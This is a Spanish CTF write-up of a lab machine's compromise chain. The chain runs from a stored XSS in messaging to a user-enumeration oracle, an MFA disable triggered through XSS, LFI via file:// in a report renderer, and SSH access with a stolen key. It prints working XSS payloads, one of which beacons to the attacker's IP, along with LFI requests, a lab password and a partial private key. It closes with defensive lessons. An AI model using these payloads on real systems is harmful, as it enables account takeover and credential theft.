# Writeup: Embedded (HackSmarter — Media)

Embedded es una máquina **Media** que expone una aplicación SaaS de almacenamiento en la nube sobre **Gunicorn/Flask**. La cadena de compromiso comienza con el acceso a la aplicación con credenciales de bajo privilegio (`brian`), el descubrimiento de una **XSS almacenada** en la mensajería interna y de una **enumeración de usuarios** a través del endpoint `/update_profile`. Con el usuario `tommy` identificado y la contraseña filtrada durante OSINT, se utiliza la XSS para **deshabilitar el MFA de `tommy`** mediante una llamada a `/api/mfa/disable` desde su sesión. Una vez autenticado como `tommy`, se descubre la funcionalidad `/dashboard/report`, que procesa HTML renderizado y **resuelve URLs** a través de un backend que admite `file://`, permitiendo **LFI**: lectura de `/etc/passwd` y de la **clave privada SSH** de `tommy`. Finalmente, el acceso SSH por el puerto 2222 (contenedor Debian) permite leer la flag.

---

## Fase 1: Reconocimiento

Escaneo de puertos completo:

```bash
sudo nmap -sS --min-rate 500 -p- -Pn -n -vv 10.1.148.194 -oG allPorts
```

**Resultado (extracto):**

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-14 13:48 -0500
Discovered open port 22/tcp on 10.1.148.194
Discovered open port 8080/tcp on 10.1.148.194
Discovered open port 2222/tcp on 10.1.148.194
Completed SYN Stealth Scan at 13:50, 137.97s elapsed (65535 total ports)
Nmap scan report for 10.1.148.194
Host is up, received user-set (0.085s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE      REASON
22/tcp   open  ssh          syn-ack ttl 62
2222/tcp open  EtherNetIP-1 syn-ack ttl 61
8080/tcp open  http-proxy   syn-ack ttl 61
```

Escaneo de servicios y versiones:

```bash
nmap -sCV -p 22,2222,8080 10.1.148.194 -oN targeted
```

**Resultado:**

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-14 13:51 -0500
Nmap scan report for 10.1.148.194
Host is up (0.080s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 76:63:df:05:a5:59:71:8d:3a:2e:35:8c:5c:33:e5:87 (ECDSA)
|_  256 cd:7a:84:63:e0:f7:22:32:18:aa:bd:1a:3e:ee:12:2a (ED25519)
2222/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
8080/tcp open  http    Gunicorn
|_http-server-header: gunicorn
|_http-title: Did not follow redirect to /login
```

**Observaciones clave:**

- **Dos SSH**: puerto **22** (OpenSSH 9.6p1 sobre Ubuntu) y puerto **2222** (OpenSSH 10.0p2 sobre Debian). El segundo es típico de un **contenedor Docker** (Debian 13) que ejecuta la aplicación.
- **HTTP** en el puerto **8080** servido por **Gunicorn** (Flask), redirigiendo a `/login`.
- La aplicación es una plataforma de almacenamiento en la nube SaaS.

---

## Fase 2: Enumeración de la aplicación web

Autenticación con las credenciales proporcionadas (`brian:HackSmarter123!`). El dashboard muestra información estática y una funcionalidad para **activar MFA** (código QR compatible con Google Authenticator).

Se identifican tres funcionalidades relevantes:

1. **`/messages/send`** — envío de mensajes a otros usuarios.
2. **`/update_profile`** — cambio del nombre de usuario.
3. **`/mfa`** — verificación del código MFA durante el login.

### 2.1 XSS almacenada en la mensajería

Se envía un mensaje a `brian` (a sí mismo) con un `<img>` que apunta a nuestra máquina:

**Solicitud:**

```http
POST /messages/send HTTP/1.1
Host: 10.1.148.194:8080
Content-Type: application/x-www-form-urlencoded
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ayA70w.0F5KfKUnPIcCAb1tRQBoJWdCnD8

recipient=brian&body=%3Cimg+src%3Dhttp%3A%2F%2F10.200.142.96%3A4444%2Ftest%3E%3C%2Fimg%3E
```

**Resultado en el listener:**

```
nc -nlvp 4444
listening on [any] 4444 ...
connect to [10.200.142.96] from (UNKNOWN) [10.200.142.96] 52172
GET /test HTTP/1.1
Host: 10.200.142.96:4444
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: image/avif,image/webp,image/png,image/svg+xml,image/*;q=0.8,*/*;q=0.5
Referer: http://10.1.148.194:8080/
```

**Hallazgo:** la XSS es **almacenada** y se ejecuta cuando el destinatario visualiza el mensaje en su sesión. Es el vector para ejecutar acciones en nombre de otro usuario.

### 2.2 Enumeración de usuarios vía `/update_profile`

El endpoint permite cambiar el nombre de usuario:

**Solicitud:**

```http
POST /update_profile HTTP/1.1
Host: 10.1.148.194:8080
Content-Type: application/x-www-form-urlencoded
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ayBkDA.A4WtwWoRlY79eIsKbkIcF1fwT2g

username=brian2
```

**Respuesta:** `Profile updated successfully`.

**Hallazgo:** la aplicación valida que el nuevo nombre no esté en uso. Si se intenta cambiar a un nombre existente, la respuesta será distinta (colisión). Esto actúa como un **oráculo de enumeración de usuarios**: podemos probar todos los nombres de la lista `usernames.txt` y ver cuál devuelve error de "ya existe".

Se automatiza con un script en Python que hace una petición por usuario y clasifica la respuesta:

```python
def classify(r):
    body = r.text.lower()
    if "success" in body:
        return "ok"
    if any(w in body for w in ["taken", "already", "exist", "used",
                                "duplicate", "in use", "conflict"]):
        return "exists"
    if r.status_code == 409:
        return "exists"
    return f"unknown:{r.status_code}"
```

**Resultado:**

```
[+] 1 usuarios existentes:
    tommy
[*] Guardados en existing_users.txt
```

**Hallazgo:** el único usuario adicional en la plataforma es **`tommy`**.

---

## Fase 3: Bypass de MFA

### 3.1 El login de `tommy` requiere MFA

Se intenta autenticar como `tommy` con la contraseña filtrada durante OSINT (`cJ2yxWMs3XEHbO`). La aplicación redirige a `/mfa`:

**Solicitud:**

```http
POST /mfa HTTP/1.1
Host: 10.1.148.194:8080
Content-Type: application/x-www-form-urlencoded
Cookie: session=eyJwcmVfbWZhX3VzZXJfaWQiOjJ9.ayBmyQ.waqi13YyQlOT-Eq82ItSVvU23rU

token=000000
```

**Hallazgo:** la contraseña de `tommy` es correcta (`pre_mfa_user_id: 2`), pero está bloqueado por **MFA**.

### 3.2 Deshabilitar MFA vía XSS

En el dashboard de `brian` se observa el HTML que gestiona el MFA:

```html
<div class="security-status">
    <div class="status-indicator safe">
        <span class="icon">✓</span> MFA is Enabled
    </div>
    <button onclick="fetch('/api/mfa/disable', {method: 'POST'}).then(() => window.location.reload())"
            class="btn btn-secondary btn-sm mt-10">Disable MFA</button>
</div>
```

**Hallazgo:** el endpoint `/api/mfa/disable` desactiva el MFA del **usuario de la sesión actual**. Si conseguimos que `tommy` lo invoque en su propia sesión, su MFA quedará deshabilitado.

Se envía a `tommy` un mensaje con una XSS que ejecuta `fetch('/api/mfa/disable', {method:'POST'})` y exfiltra el código de respuesta a nuestra máquina:

**Solicitud:**

```http
POST /messages/send HTTP/1.1
Host: 10.1.148.194:8080
Content-Type: application/x-www-form-urlencoded
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ayBnpg.79mEGeRoDTBunO-W4H7pPoWO0sA

recipient=tommy&body=%3Cimg+src%3Dx+onerror%3D%22fetch%28%27%2Fapi%2Fmfa%2Fdisable%27%2C%7Bmethod%3A%27POST%27%7D%29.then%28r%3D%3E%7Bnew+Image%28%29.src%3D%27http%3A%2F%2F10.200.142.96%3A8000%2Fmfa_%27%2Br.status%7D%29%22%3E
```

**Resultado en el listener:**

```
python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.1.148.194 - - [14/Dec/2026 17:10:58] code 404, message File not found
10.1.148.194 - - [14/Dec/2026 17:10:58] "GET /mfa_200 HTTP/1.1" 404 -
```

**Hallazgo:** `tommy` ha ejecutado el `fetch`. La respuesta `200` confirma que el MFA ha sido deshabilitado.

### 3.3 Acceso como `tommy`

Con el MFA deshabilitado y la contraseña `cJ2yxWMs3XEHbO`, se autentica como `tommy`. La sesión resultante tiene acceso a una funcionalidad adicional: **generar reportes** en `/dashboard/report`.

---

## Fase 4: Funcionalidad de reportes y LFI

`tommy` dispone de un editor de informes basado en **Jodit**, un editor WYSIWYG que permite editar el HTML fuente. El formulario envía el campo `report_html`:

**Solicitud:**

```http
POST /dashboard/report HTTP/1.1
Host: 10.1.148.194:8080
Content-Type: application/x-www-form-urlencoded
Cookie: session=eyJ1c2VyX2lkIjoyfQ.ayBpwQ.1EVASr22JPeS5uJhHeqXIQsW41E

report_html=%3Cp%3ETest%3C%2Fp%3E
```

**Respuesta:**

```html
<div class="report-output mt-20">
    <h3>Report Output:</h3>
    <div class="report-preview p-20" style="background: rgba(255,255,255,0.1); border-radius: 8px;">
        <p>Test</p>
    </div>
</div>
```

### 4.1 HTML injection

Se inyecta HTML sin procesar y se refleja en la respuesta:

```http
report_html=<h4>Test</h4>
```

**Respuesta:** se renderiza como `<h4>Test</h4>`. Confirmado **HTML injection**.

### 4.2 Path traversal

Se intenta leer un archivo local con un `img`:

```http
report_html=<img+src%3d"../../../../../etc/passwd">
```

**Respuesta:**

```html
<img src="../../../../../etc/passwd" alt="Error loading: unknown url type: '../../../../../etc/passwd'">
```

**Análisis:** el backend intenta interpretar `src` como una **URL** y falla porque la ruta relativa no tiene esquema. Esto indica que el servidor usa un manejador tipo `urllib`/`requests` que **solo acepta URLs con esquema**. Hay que proporcionar un esquema válido.

### 4.3 LFI vía `file://`

Se usa el esquema `file://` apuntando a `/etc/passwd`:

```http
report_html=<img+src%3d"file%3a///etc/passwd">
```

**Respuesta (extracto):**

```html
<img src="data:image/jpeg;base64,cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaApkYWVtb246eDoxOjE6ZGFlbW9uOi91c3Ivc2JpbjovdXNyL3NiaW4vbm9sb2dpbgpiaW46eDoyOjI6YmluOi9iaW46L3Vzci9zYmluL25vbG9naW4K...">
```

Al decodificar el `base64`:

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
sshd:x:995:65534:sshd user:/run/sshd:/usr/sbin/nologin
tommy:x:1000:1000::/home/tommy:/bin/bash
```

**Hallazgo:** el backend **fetcha la URL y devuelve el contenido como `data:image/jpeg;base64,...`**. Con `file://` se convierte en **LFI** con lectura arbitraria de archivos legibles por `www-data`.

### 4.4 Lectura de la clave SSH de `tommy`

```http
report_html=<img+src%3d"file%3a///home/tommy/.ssh/id_rsa">
```

Se decodifica el base64 y se obtiene la clave privada OpenSSH:

```
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn
NhAAAAAwEAAQAAAQEAlZSfVLB8t9gFfxwPlGivok1SbR0QQxOitM7e1HZRIjPiqjlYTPEV
EFmxGUO7ZgvUVWvdyJdK1O9GPX9fhc5UudalAvcrKy98I8E3N6X7HG/Yyot7DK78P/cY0J
HM6LSFW1yg3t+mr9D1HyIXGYFa1ldFQz7k1nKYJhxZkGg43swCkh4H81dGLD5cnIt5qzjw
...
-----END OPENSSH PRIVATE KEY-----
```

**Hallazgo:** clave privada SSH de `tommy`. Se guarda como `id_rsa`.

---

## Fase 5: Acceso SSH y flag

Con la clave, se accede por SSH al puerto **2222** (OpenSSH Debian, contenedor Docker):

```bash
ssh tommy@10.1.148.194 -i id_rsa -p 2222
```

**Resultado:**

```
Linux fcde7e46a443 6.17.0-1019-aws #19~24.04.1-Ubuntu SMP Tue Jun 23 18:53:06 UTC 2026 x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.

tommy@fcde7e46a443:~$ id
uid=1000(tommy) gid=1000(tommy) groups=1000(tommy)
tommy@fcde7e46a443:~$ ls
flag.txt
```

**Hallazgo:** acceso como `tommy` en el contenedor y lectura de la flag final en `~/flag.txt`.

---

## 📌 Conclusión

1. **Reconocimiento** → dos SSH (22 en Ubuntu, 2222 en contenedor Debian) y Gunicorn/Flask en 8080.
2. **Enumeración web** → login con `brian`; funcionalidades `/messages/send`, `/update_profile`, `/mfa`.
3. **XSS almacenada** → `/messages/send` renderiza HTML sin escapar; se ejecuta en la sesión del destinatario.
4. **Enumeración de usuarios** → `/update_profile` valida duplicados; se automatiza el oráculo y se identifica `tommy`.
5. **Bypass de MFA** → `tommy` requiere MFA; se envía una XSS que invoca `/api/mfa/disable` desde su sesión.
6. **Acceso como `tommy`** → login con la contraseña filtrada; nueva funcionalidad `/dashboard/report`.
7. **LFI** → `report_html` con `<img src="file://...">` → backend fetcha la URL y devuelve el contenido en base64.
8. **Lectura de clave SSH** → `file:///home/tommy/.ssh/id_rsa` → clave privada de `tommy`.
9. **SSH** → puerto 2222 → flag final.

---

## 📚 Lecciones aprendidas

1. **La mensajería interna sin sanitización es XSS almacenada**  
   Un campo de mensaje que se renderiza como HTML en el destinatario es un vector clásico. Escapar el HTML o renderizar como texto plano en el cliente.

2. **Los oráculos de enumeración de usuarios están en cualquier endpoint de "ya existe"**  
   `/update_profile` valida duplicados. Cualquier endpoint que devuelva "username taken" permite enumerar. Usar respuestas genéricas y rate limiting.

3. **El MFA se puede deshabilitar por API sin re-autenticación**  
   `/api/mfa/disable` no reautentica con contraseña. Combinado con XSS almacenada, permite saltarse el MFA. Endpoints sensibles deben exigir re-autenticación.

4. **El procesamiento de HTML en el servidor con `img src` es SSRF/LFI**  
   El backend fetcha las URLs del HTML. Con `file://` se convierte en LFI. Bloquear esquemas (`file://`, `gopher://`) y validar la URL antes de fetchearla.

5. **El error "unknown url type" revela el mecanismo de fetch**  
   La respuesta con `unknown url type` delata que el backend usa un manejador de URLs. La corrección inmediata es probar `file://`.

6. **Un contenedor con SSH permite post-explotación directa**  
   La clave privada expuesta por LFI lleva a acceso SSH al contenedor. La flag está en el home del usuario. Segmentar el acceso SSH y restringir la lectura de claves privadas.

